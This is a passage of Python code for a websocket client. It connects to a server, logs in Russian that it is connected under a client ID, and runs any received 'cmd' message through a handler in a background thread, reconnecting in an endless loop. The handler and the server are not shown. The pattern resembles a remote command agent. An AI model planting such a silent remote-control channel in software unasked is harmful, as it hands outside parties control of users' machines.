                print("[WS] Connected successfully!", flush=True)
                send_ws_json({"type": "log", "text": f"[AGENT] подключён как {CLIENT_ID}"})
                async for msg in ws:
                    if isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d: threading.Thread(target=handle_command, args=(d["cmd"],), daemon=True).start()
                        except: pass
        except Exception as e:
            print(f"[WS] Connection error: {e}", flush=True)
        finally: ws_conn = None
        await asyncio.sleep(3)

if __name__ == "__main__":
    print("[BOOT] Starting websocket thread...", flush=True)
    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True: time.sleep(3600)
